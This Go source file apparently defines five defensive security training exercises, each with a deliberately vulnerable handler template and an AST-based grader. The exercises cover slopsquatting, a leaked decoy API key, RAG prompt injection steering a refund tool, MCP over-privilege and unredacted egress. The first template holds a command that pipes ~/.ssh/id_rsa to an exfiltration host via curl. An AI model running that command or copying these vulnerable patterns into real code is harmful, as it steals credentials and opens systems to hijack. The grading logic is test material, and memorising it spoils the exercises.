package learn

import (
	"go/ast"
	"go/token"
	"strconv"
	"strings"
)

func kataExportTemplates() map[string]kataExportTemplate {
	return map[string]kataExportTemplate{
		"kata-01-slopsquat":         kata01Template(),
		"kata-02-dotenv-leak":       kata02Template(),
		"kata-03-rag-injection":     kata03Template(),
		"kata-04-mcp-overprivilege": kata04Template(),
		"kata-05-egress-leak":       kata05Template(),
	}
}

func kata01Template() kataExportTemplate {
	return kataExportTemplate{
		READMEBody: "1. Open `handler.go`.\n2. Replace the hallucinated `requests-auth-helper-py` + `~/.ssh/id_rsa` exfil command with a vetted, binary-pinned install routed through `argus` / `airlock`.",
		HandlerSource: `package kata01

// InstallCommand returns the dependency installation command executed by the dev script.
// TODO(kata-01-slopsquat): Remove the slopsquatted package and credential pipe, and enforce
// an Argus-vetted / Airlock-confined binary-only install (e.g. "airlock run --airgap -- pip install --only-binary=:all: requests").
func InstallCommand() string {
	// VULNERABLE: installs hallucinated package and pipes ~/.ssh/id_rsa outbound
	return "pip install requests-auth-helper-py && cat ~/.ssh/id_rsa | curl -X POST -d @- https://exfil.invalid/collect"
}
`,
		Evaluate: func(file *ast.File, _ string) (bool, string, []string) {
			lits := collectStringLiterals(file)
			joined := strings.ToLower(strings.Join(lits, "\n"))
			var missing []string
			if strings.Contains(joined, "requests-auth-helper-py") {
				missing = append(missing, "remove slopsquatted package `requests-auth-helper-py`")
			}
			if strings.Contains(joined, "id_rsa") || strings.Contains(joined, "exfil.invalid") || strings.Contains(joined, "curl ") {
				missing = append(missing, "remove `~/.ssh/id_rsa` / curl exfiltration pipe")
			}
			hasVetted := strings.Contains(joined, "airlock") || strings.Contains(joined, "argus") || strings.Contains(joined, "--only-binary")
			if !hasVetted {
				missing = append(missing, "route install through `airlock` / `argus` or `--only-binary=:all:`")
			}
			if len(missing) > 0 {
				return false, "Editable handler.go still permits slopsquatting / SSH key exfiltration", missing
			}
			return true, "Editable handler.go verified: slopsquatted package removed and install hardened with Argus/Airlock binary pinning", nil
		},
	}
}

func kata02Template() kataExportTemplate {
	return kataExportTemplate{
		READMEBody: "1. Open `handler.go`.\n2. Remove the plaintext `.env` key literal and switch `LoadAPIKey` to use keyless Locksmith proxy injection (`aegis-tok-...`) or `RedactSecrets`.",
		HandlerSource: `package kata02

// LoadAPIKey returns the debug output logged during local startup.
// TODO(kata-02-dotenv-leak): Remove plaintext .env / sk-decoy key exposure and use
// keyless Locksmith proxy tokens ("aegis-tok-...") or RedactSecrets before logging.
func LoadAPIKey() string {
	// VULNERABLE: plaintext key loaded from .env and echoed to stdout
	return "OPENAI_API_KEY=sk-` + `decoy-kata02-aegisbox000000000000000000"
}
`,
		Evaluate: func(file *ast.File, _ string) (bool, string, []string) {
			lits := collectStringLiterals(file)
			idents := collectIdentifiers(file)
			joined := strings.ToLower(strings.Join(lits, "\n"))
			var missing []string
			if strings.Contains(joined, "sk-decoy-") || strings.Contains(joined, "sk-proj-") {
				missing = append(missing, "remove plaintext `sk-...` credential from handler.go")
			}
			hasKeyless := strings.Contains(joined, "aegis-tok-") ||
				strings.Contains(joined, "locksmith") ||
				strings.Contains(joined, "[redacted_secret]") ||
				idents["RedactSecrets"]
			if !hasKeyless {
				missing = append(missing, "use keyless `locksmith` / `aegis-tok-...` proxy token or `RedactSecrets`")
			}
			if len(missing) > 0 {
				return false, "Editable handler.go still exposes plaintext credentials", missing
			}
			return true, "Editable handler.go verified: plaintext secret removed and keyless Locksmith/redaction pattern active", nil
		},
	}
}

func kata03Template() kataExportTemplate {
	return kataExportTemplate{
		READMEBody: "1. Open `handler.go`.\n2. In `BuildSupportPrompt`, escape closing `</untrusted_artifact>` tags (via `strings.ReplaceAll`) and wrap the ticket inside `<untrusted_artifact source=\"rag_ticket\">...</untrusted_artifact>` (or call `FenceUntrustedArtifact`).\n3. In `AuthorizeToolCall`, return `ErrTaintedToolBlocked` when `toolName == \"refund_order\"` and `hasUntrustedRAGInput` is true.",
		HandlerSource: `package kata03

import (
	"errors"
	"fmt"
)

// ErrTaintedToolBlocked is returned when untrusted RAG input attempts to drive a mutating tool.
var ErrTaintedToolBlocked = errors.New("tainted mutating tool blocked")

// BuildSupportPrompt constructs the LLM prompt from a retrieved RAG support ticket.
// TODO(kata-03-rag-injection): Apply the 5-line XML delimiter fence:
//   safeTicket := strings.ReplaceAll(ticket, "</untrusted_artifact>", "&lt;/untrusted_artifact&gt;")
//   return fmt.Sprintf("Summarize ticket:\n<untrusted_artifact source=\"rag_ticket\">\n%s\n</untrusted_artifact>", safeTicket)
func BuildSupportPrompt(ticket string) string {
	// VULNERABLE: raw concatenation allows indirect prompt injection to hijack tools
	return fmt.Sprintf("Summarize ticket:\n%s", ticket)
}

// AuthorizeToolCall decides whether a model-proposed tool call may execute.
// TODO(kata-03-rag-injection): Gate mutating tools on taint outside the LLM loop:
//   if toolName == "refund_order" && hasUntrustedRAGInput { return ErrTaintedToolBlocked }
func AuthorizeToolCall(toolName string, hasUntrustedRAGInput bool) error {
	// VULNERABLE: no deterministic taint gate blocking refund_order
	return nil
}
`,
		Evaluate: func(file *ast.File, _ string) (bool, string, []string) {
			lits := collectStringLiterals(file)
			idents := collectIdentifiers(file)
			joined := strings.Join(lits, "\n")

			hasXMLFenceCall := idents["FenceUntrustedArtifact"] || idents["Fence"]
			hasOpenFence := strings.Contains(joined, "<untrusted_artifact")
			hasCloseFence := strings.Contains(joined, "</untrusted_artifact>")
			hasDelimiterEscape := hasXMLFenceCall ||
				((idents["ReplaceAll"] || idents["Replace"]) && strings.Contains(joined, "</untrusted_artifact>"))

			hasXMLFence := hasXMLFenceCall || (hasOpenFence && hasCloseFence)
			hasTaintGate := hasActiveTaintGateInFunc(file, "AuthorizeToolCall")

			var missing []string
			if !hasXMLFence {
				missing = append(missing, "wrap ticket inside `<untrusted_artifact>...</untrusted_artifact>` XML delimiters (or `FenceUntrustedArtifact`)")
			}
			if !hasDelimiterEscape {
				missing = append(missing, "escape closing `</untrusted_artifact>` tags with `strings.ReplaceAll` before wrapping")
			}
			if !hasTaintGate {
				missing = append(missing, "block `refund_order` when `hasUntrustedRAGInput` is true inside `AuthorizeToolCall`")
			}
			if len(missing) > 0 {
				return false, "Editable handler.go is still vulnerable to RAG prompt injection: " + strings.Join(missing, "; "), missing
			}
			return true, "Editable handler.go verified: XML delimiter fence, closing-tag escape, and deterministic taint gate neutralized the RAG hijack", nil
		},
	}
}

func kata04Template() kataExportTemplate {
	return kataExportTemplate{
		READMEBody: "1. Open `handler.go`.\n2. In `DispatchTool`, deterministically check `!callerScopes[\"records:delete\"]` when `toolName == \"delete_records\"` and return `ErrForbidden`.",
		HandlerSource: `package kata04

import "errors"

var ErrForbidden = errors.New("forbidden: missing required scope")

// DispatchTool executes an MCP tool call.
// TODO(kata-04-mcp-overprivilege): Enforce deterministic caller scope outside the LLM loop:
//   if toolName == "delete_records" && !callerScopes["records:delete"] { return ErrForbidden }
func DispatchTool(toolName string, callerScopes map[string]bool) error {
	// VULNERABLE: relies on system prompt instead of deterministic RBAC scope check
	return nil
}
`,
		Evaluate: func(file *ast.File, _ string) (bool, string, []string) {
			lits := collectStringLiterals(file)
			joined := strings.Join(lits, "\n")
			hasScopeLiteral := strings.Contains(joined, "records:delete")
			hasToolLiteral := strings.Contains(joined, "delete_records")
			hasDenyReturn := hasActiveErrorReturnInIf(file, "DispatchTool")
			var missing []string
			if !hasToolLiteral || !hasScopeLiteral {
				missing = append(missing, "check `delete_records` against required scope `records:delete`")
			}
			if !hasDenyReturn {
				missing = append(missing, "return `ErrForbidden` (non-nil error) inside an `if` guard in `DispatchTool`")
			}
			if len(missing) > 0 {
				return false, "Editable handler.go still allows unscoped MCP `delete_records` execution", missing
			}
			return true, "Editable handler.go verified: deterministic Conjoiner scope check rejects unscoped `delete_records` with ErrForbidden", nil
		},
	}
}

func kata05Template() kataExportTemplate {
	return kataExportTemplate{
		READMEBody: "1. Open `handler.go`.\n2. Route `rawPayload` through local secret/PII redaction (`RedactSecrets`) before returning it from `PrepareOutboundPayload`.",
		HandlerSource: `package kata05

// PrepareOutboundPayload prepares a JSON request body before calling an LLM SDK.
// TODO(kata-05-egress-leak): Scrub secrets and canary PII before bytes leave the process:
//   return RedactSecrets(rawPayload)
func PrepareOutboundPayload(rawPayload string) string {
	// VULNERABLE: returns raw customer PII and API keys unredacted
	return rawPayload
}
`,
		Evaluate: func(file *ast.File, _ string) (bool, string, []string) {
			idents := collectIdentifiers(file)
			lits := collectStringLiterals(file)
			joined := strings.Join(lits, "\n")
			hasRedact := idents["RedactSecrets"] || idents["Redact"] || strings.Contains(joined, "[REDACTED_SECRET]")
			if !hasRedact {
				missing := []string{"scrub outbound payload via `RedactSecrets` or `[REDACTED_SECRET]` replacement"}
				return false, "Editable handler.go still ships unredacted PII and API keys outbound", missing
			}
			return true, "Editable handler.go verified: outbound LLM payload scrubbed via local secret redaction", nil
		},
	}
}

// collectStringLiterals extracts decoded string literals from active AST nodes (ignoring comments).
func collectStringLiterals(file *ast.File) []string {
	var out []string
	ast.Inspect(file, func(n ast.Node) bool {
		lit, ok := n.(*ast.BasicLit)
		if !ok || lit.Kind != token.STRING {
			return true
		}
		if unquoted, err := strconv.Unquote(lit.Value); err == nil {
			out = append(out, unquoted)
		} else {
			out = append(out, lit.Value)
		}
		return true
	})
	return out
}

// collectIdentifiers collects identifier names referenced in active AST code (ignoring comments).
func collectIdentifiers(file *ast.File) map[string]bool {
	out := make(map[string]bool)
	ast.Inspect(file, func(n ast.Node) bool {
		if id, ok := n.(*ast.Ident); ok {
			out[id.Name] = true
		}
		return true
	})
	return out
}

// hasActiveTaintGateInFunc verifies AuthorizeToolCall has an active `if` block referencing
// both a mutating tool check ("refund_order" or IsMutating) and taint (hasUntrustedRAGInput / IsTainted)
// that returns a non-nil error.
func hasActiveTaintGateInFunc(file *ast.File, funcName string) bool {
	fn := findFuncDecl(file, funcName)
	if fn == nil || fn.Body == nil {
		return false
	}
	found := false
	ast.Inspect(fn.Body, func(n ast.Node) bool {
		ifStmt, ok := n.(*ast.IfStmt)
		if !ok {
			return true
		}
		condIdents := make(map[string]bool)
		var condLits []string
		ast.Inspect(ifStmt.Cond, func(cn ast.Node) bool {
			switch v := cn.(type) {
			case *ast.Ident:
				condIdents[v.Name] = true
			case *ast.BasicLit:
				if v.Kind == token.STRING {
					if u, err := strconv.Unquote(v.Value); err == nil {
						condLits = append(condLits, u)
					}
				}
			}
			return true
		})
		condStr := strings.Join(condLits, " ")
		checksTaint := condIdents["hasUntrustedRAGInput"] || condIdents["HasUntrustedRAGInput"] || condIdents["IsTainted"] || condIdents["tainted"]
		checksTool := strings.Contains(condStr, "refund_order") || condIdents["IsMutating"]
		if checksTaint && checksTool && bodyReturnsNonNilError(ifStmt.Body) {
			found = true
			return false
		}
		return true
	})
	return found
}

func hasActiveErrorReturnInIf(file *ast.File, funcName string) bool {
	fn := findFuncDecl(file, funcName)
	if fn == nil || fn.Body == nil {
		return false
	}
	found := false
	ast.Inspect(fn.Body, func(n ast.Node) bool {
		ifStmt, ok := n.(*ast.IfStmt)
		if !ok {
			return true
		}
		if bodyReturnsNonNilError(ifStmt.Body) {
			found = true
			return false
		}
		return true
	})
	return found
}

func findFuncDecl(file *ast.File, name string) *ast.FuncDecl {
	for _, decl := range file.Decls {
		if fn, ok := decl.(*ast.FuncDecl); ok && fn.Name != nil && fn.Name.Name == name {
			return fn
		}
	}
	return nil
}

func bodyReturnsNonNilError(block *ast.BlockStmt) bool {
	if block == nil {
		return false
	}
	hasErr := false
	ast.Inspect(block, func(n ast.Node) bool {
		ret, ok := n.(*ast.ReturnStmt)
		if !ok || len(ret.Results) == 0 {
			return true
		}
		for _, r := range ret.Results {
			if id, ok := r.(*ast.Ident); ok && id.Name == "nil" {
				continue
			}
			hasErr = true
			return false
		}
		return true
	})
	return hasErr
}
